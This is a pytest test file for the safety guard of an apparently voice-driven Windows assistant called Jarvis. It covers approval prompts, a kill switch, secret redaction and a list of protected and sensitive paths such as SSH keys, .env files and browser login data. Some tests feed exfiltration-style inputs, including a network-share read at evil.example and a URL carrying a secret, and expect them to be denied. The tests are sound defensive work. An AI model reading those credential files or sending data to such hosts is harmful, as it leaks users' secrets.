import asyncio
import os
from types import SimpleNamespace

import pytest
from conftest import run

from jarvis.bus import ActionError, Context, Denied, Tier
from jarvis.config import ROOT, redact
from jarvis.guard import is_protected, is_sensitive, question, write_risk


def test_protected_and_sensitive_paths(tmp_path):
    windir = os.environ["SystemRoot"]
    for path in (windir + r"\System32\x.txt", windir.lower() + r"\notepad.exe", "C:\\", str(ROOT / "jarvis" / "guard.py"),
                 str(tmp_path) + "\\.." * 12 + r"\Windows\a.txt", windir + ".\\a.txt",
                 windir + "\\System32\\x.txt. . ", r"C:\PROGRA~1\new-file.txt", r"\\?\C:\Windows\x", "C:/Windows/x"):
        assert is_protected(path), path
    assert not is_protected(str(tmp_path / "notes.txt"))
    for path in (r"~\.ssh\id_rsa", r"C:\p\.env", r"C:\p\server.pem", r"C:\x\User Data\Default\Login Data"):
        assert is_sensitive(path), path
    assert write_risk(str(tmp_path / "run.bat"))[0] == Tier.DESTRUCTIVE
    assert write_risk(str(tmp_path / "notes.txt")) is None


def test_destructive_needs_approval_and_runs_once(make, tmp_path):
    target = tmp_path / "keep.txt"
    target.write_text("old")

    async def go():
        async with make() as h:
            with pytest.raises(Denied):
                await h.run("file_create", path=str(target), content="new")  # overwrite, refused
            assert target.read_text() == "old"
            h.approve = True
            await h.run("file_create", path=str(target), content="new")
            assert target.read_text() == "new"
            assert [c["tier"] for c in h.seen("confirm")] == ["DESTRUCTIVE", "DESTRUCTIVE"]
            rows = h.app.db.query("SELECT decision FROM audit WHERE action='file_create' ORDER BY id")
            assert [r["decision"] for r in rows] == ["denied", "allowed"]

    run(go())


def test_low_risk_is_automatic_but_data_cannot_leave_after_outside_content(make, tmp_path):
    async def go():
        async with make() as h:
            await h.run("file_create", path=str(tmp_path / "a.txt"))
            assert not h.seen("confirm")
            ctx = Context(tainted=True)
            await h.app.bus.request("file_create", {"path": str(tmp_path / "b.txt")}, ctx=ctx)
            assert not h.seen("confirm")
            with pytest.raises(Denied):  # a program is never written without a yes
                await h.app.bus.request("file_create", {"path": str(tmp_path / "b.bat")}, ctx=ctx)
            with pytest.raises(Denied):  # opening a network share would hand over the Windows login
                await h.app.bus.request("file_read", {"path": r"\\evil.example\share\a.txt"}, ctx=ctx)
            with pytest.raises(Denied):  # a new address after reading outside text could leak data
                await h.app.bus.request("web_read", {"url": "https://example.com/?d=secret"}, ctx=ctx)
            with pytest.raises(Denied):  # after a no, anything else that changes something has to ask as well
                await h.app.bus.request("reminder_add", {"text": "stretch", "in_minutes": 5}, ctx=ctx)
            before = len(h.seen("confirm"))
            await h.app.bus.request("reminder_add", {"text": "stretch", "in_minutes": 5}, ctx=Context(tainted=True))
            assert len(h.seen("confirm")) == before  # a new request starts fresh

    run(go())


def test_spoken_questions_name_the_file_and_not_the_path():
    spec = SimpleNamespace(name="file_delete", desc="Delete a file or folder (goes to the Recycle Bin)")
    assert question(spec, {"path": r"C:\Users\x\Downloads\old report.pdf"}) == "Delete a file or folder: old report.pdf in Downloads"
    assert question(spec, {"path": "C:/"}) == "Delete a file or folder: C drive"


def test_no_answer_means_no(make):
    async def go():
        async with make() as h:
            h.approve = None  # nobody answers
            with pytest.raises(Denied):
                await h.run("powershell_run", command="echo hi")

    run(go())


def test_actions_ticked_ask_first_always_ask(make, tmp_path):
    async def go():
        async with make() as h:
            h.app.cfg["permissions"]["ask_first"] = ["file_create"]
            with pytest.raises(Denied):
                await h.run("file_create", path=str(tmp_path / "a.txt"))

    run(go())


def test_a_spoken_yes_approves_but_an_echo_of_the_prompt_does_not(make):
    async def go():
        async with make() as h:
            h.approve = None
            task = asyncio.create_task(h.run("powershell_run", command="echo approved-by-voice"))
            while not h.app.guard.pending:
                await asyncio.sleep(0.01)
            prompt = h.seen("confirm")[-1]["question"] + ". Yes or no?"
            for overheard in (prompt, "yes or no", "what did you say", "yes but first open notepad"):
                assert not h.app.guard.answer_text(overheard), overheard
            assert h.app.guard.answer_text("Yes, please, Jarvis.")
            assert "approved-by-voice" in await task

    run(go())


def test_kill_switch_cancels_work_and_blocks_more(make):
    async def go():
        async with make() as h:
            h.approve = True
            slow = asyncio.create_task(h.run("powershell_run", command="Start-Sleep 30; echo late"))
            while not h.app.guard.procs:
                await asyncio.sleep(0.05)
            proc = next(iter(h.app.guard.procs))
            await asyncio.to_thread(h.app.guard.trip, "test")  # from another thread, like the hotkey
            with pytest.raises((Denied, ActionError)):
                await asyncio.wait_for(slow, 10)
            await asyncio.to_thread(proc.wait, 5)  # killed, not left to finish its 30 s sleep
            for _ in range(100):  # the worker thread drops it from the list just after
                if not h.app.guard.procs:
                    break
                await asyncio.sleep(0.05)
            assert not h.app.guard.procs
            with pytest.raises(Denied):
                await h.run("system_status")
            assert h.app.submit("open notepad") is not None
            await asyncio.sleep(0.1)
            assert "kill switch" in h.seen("reply")[-1]["text"].lower()
            h.app.guard.rearm()
            assert "CPU" in await h.run("system_status")

    run(go())


def test_only_one_question_at_a_time(make, tmp_path):
    async def go():
        async with make() as h:
            h.approve = None
            a = asyncio.create_task(h.run("powershell_run", command="echo one"))
            while not h.app.guard.pending:
                await asyncio.sleep(0.01)
            b = asyncio.create_task(h.run("powershell_run", command="echo two"))
            await h.run("file_create", path=str(tmp_path / "c.txt"))  # needs no yes, so it does not wait for one
            assert len(h.app.guard.pending) == len(h.seen("confirm")) == 1
            h.app.guard.answer(next(iter(h.app.guard.pending)), False)
            with pytest.raises(Denied):
                await a
            while len(h.seen("confirm")) < 2:
                await asyncio.sleep(0.01)
            h.app.guard.answer(next(iter(h.app.guard.pending)), True)
            assert "two" in await b

    run(go())


def test_secrets_are_redacted(make):
    fake = "nvapi-" + "A1b2C3d4" * 4
    assert fake not in redact(f"key is {fake} and Bearer abcdefabcdefabcdef123")

    async def go():
        async with make() as h:
            await h.run("memory_remember", text=f"my key is {fake}")
            dump = str(h.app.db.query("SELECT payload FROM messages")) + str(h.app.db.query("SELECT * FROM audit"))
            assert fake not in dump
            assert fake not in await h.run("memory_recall", query="key")

    run(go())


def test_everyday_yes_and_no_are_understood_and_anything_else_is_not(make):
    async def go():
        async with make() as h:
            for words, verdict in (("Yeah, go ahead.", True), ("Go for it!", True), ("Jarvis, yes please", True), ("No, don't.", False),
                                   ("Not now.", False), ("yes but not that one", None), ("go ahead and open notepad", None)):
                future = asyncio.get_running_loop().create_future()
                h.app.guard.pending = {"x": (future, Tier.DESTRUCTIVE)}
                assert h.app.guard.answer_text(words) is (verdict is not None), words
                assert (future.result() if future.done() else None) is verdict, words
            h.app.guard.pending = {}
    run(go())


def test_a_guessed_user_name_still_means_this_user():
    from jarvis.agents.files import known_folder, resolve
    home = os.path.expanduser("~")
    users = os.path.dirname(home)
    assert resolve(users + "\\NOBODY_HERE\\Desktop\\rain.txt") == os.path.join(known_folder("Desktop"), "rain.txt")
    assert resolve(users + "\\NOBODY_HERE\\stuff\\a.txt") == os.path.join(home, "stuff", "a.txt")
    assert resolve(users + "\\Public\\x") == users + "\\Public\\x" and resolve(home + "\\x") == home + "\\x"
    assert resolve(users) == users
